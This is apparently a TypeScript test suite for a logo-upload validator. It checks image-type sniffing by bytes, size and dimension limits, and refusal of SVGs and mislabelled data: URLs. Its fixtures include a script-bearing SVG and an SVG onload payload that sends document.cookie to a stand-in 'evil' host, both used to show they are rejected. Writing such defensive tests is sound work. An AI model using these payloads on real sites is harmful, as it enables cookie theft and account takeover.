import { describe, expect, it } from "vitest";
import { checkLogo, imageSize, LOGO_MAX_BYTES, logoDataUrl, parseDataUrl, sniffImageType } from "../src/files/logo.ts";

function png(width: number, height: number): Uint8Array {
  const b = new Uint8Array(64);
  b.set([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 13, 0x49, 0x48, 0x44, 0x52]);
  const v = new DataView(b.buffer);
  v.setUint32(16, width);
  v.setUint32(20, height);
  return b;
}
function jpeg(width: number, height: number): Uint8Array {
  // SOI, an APP0 of length 16, then SOF0: length, precision, height, width.
  const b = new Uint8Array(40);
  b.set([0xff, 0xd8, 0xff, 0xe0, 0x00, 0x10]);
  b.set([0xff, 0xc0, 0x00, 0x11, 0x08, height >> 8, height & 255, width >> 8, width & 255], 20);
  return b;
}
const webp = () => new Uint8Array([0x52, 0x49, 0x46, 0x46, 0, 0, 0, 0, 0x57, 0x45, 0x42, 0x50, 0x56, 0x50, 0x38, 0x20]);
const text = (s: string) => new TextEncoder().encode(s);

describe("sniffImageType", () => {
  it("reads PNG, JPEG and WebP from their bytes, and names an SVG, with or without a BOM or an XML prolog", () => {
    expect(sniffImageType(png(1, 1))).toBe("image/png");
    expect(sniffImageType(jpeg(1, 1))).toBe("image/jpeg");
    expect(sniffImageType(webp())).toBe("image/webp");
    expect(sniffImageType(text("  <svg xmlns='http://www.w3.org/2000/svg'><script>alert(1)</script></svg>"))).toBe("image/svg+xml");
    expect(sniffImageType(text("﻿<?xml version='1.0'?><svg/>"))).toBe("image/svg+xml");
    expect(sniffImageType(text("GIF89a"))).toBeNull();
  });
});

describe("checkLogo", () => {
  it("script in a logo: an SVG is refused by its bytes, whatever it was called, and named so the refusal can say so", () => {
    const svg = text("<svg onload='fetch(`https://evil/`+document.cookie)'/>");
    expect(checkLogo(svg)).toEqual({ ok: false, reason: "type", found: "image/svg+xml", types: ["image/png", "image/jpeg", "image/webp"] });
  });

  it("a type the product does not take is refused even when it is a real image", () => {
    expect(checkLogo(webp(), { types: ["image/png", "image/jpeg"] })).toMatchObject({ ok: false, reason: "type", found: "image/webp" });
  });

  it("caps the size at the product's limit, else the documented default", () => {
    expect(checkLogo(new Uint8Array(0))).toEqual({ ok: false, reason: "empty" });
    const big = new Uint8Array(LOGO_MAX_BYTES + 1);
    big.set(png(10, 10));
    expect(checkLogo(big)).toEqual({ ok: false, reason: "too_large", maxBytes: LOGO_MAX_BYTES });
    expect(checkLogo(png(10, 10), { maxBytes: 32 })).toEqual({ ok: false, reason: "too_large", maxBytes: 32 });
  });

  it("decompression bomb: pixel sides are read from the header and held to the rule before anything draws it", () => {
    const rules = { types: ["image/png", "image/jpeg"] as const, minSide: 16, maxSide: 2000 };
    expect(checkLogo(png(60_000, 60_000), rules)).toEqual({ ok: false, reason: "too_big", maxSide: 2000 });
    expect(checkLogo(jpeg(8, 400), rules)).toEqual({ ok: false, reason: "too_small", minSide: 16 });
    const ok = checkLogo(jpeg(300, 200), rules);
    expect(ok).toMatchObject({ ok: true, type: "image/jpeg", width: 300, height: 200 });
    expect(ok.ok && ok.sha256).toMatch(/^[0-9a-f]{64}$/);
    // A header cut short is unreadable, not a pass.
    expect(checkLogo(png(1, 1).subarray(0, 20), rules)).toEqual({ ok: false, reason: "unreadable" });
  });

  it("reads a PNG header past 2^31 pixels as a number, not a negative", () => {
    expect(imageSize(png(0xffffffff, 1), "image/png")).toEqual({ width: 0xffffffff, height: 1 });
  });
});

describe("data: URLs", () => {
  it("label smuggling: the type a data: URL claims is only a claim, and the logo is relabelled with what its bytes are", () => {
    const svg = text("<svg/>");
    const smuggled = `data:image/png;base64,${Buffer.from(svg).toString("base64")}`;
    const parsed = parseDataUrl(smuggled)!;
    expect(parsed.claimed).toBe("image/png");
    expect(checkLogo(parsed.bytes)).toMatchObject({ ok: false, found: "image/svg+xml" });

    const jpg = jpeg(10, 10);
    const mislabelled = parseDataUrl(`data:image/png;base64,${Buffer.from(jpg).toString("base64")}`)!;
    const checked = checkLogo(mislabelled.bytes);
    expect(checked.ok && logoDataUrl(mislabelled.bytes, checked.type)).toBe(`data:image/jpeg;base64,${Buffer.from(jpg).toString("base64")}`);
  });

  it("refuses what is not a base64 data: URL", () => {
    expect(parseDataUrl("https://example.com/logo.png")).toBeNull();
    expect(parseDataUrl("data:image/png,raw")).toBeNull();
    expect(parseDataUrl("data:image/png;base64,ab=c")).toBeNull();
  });
});
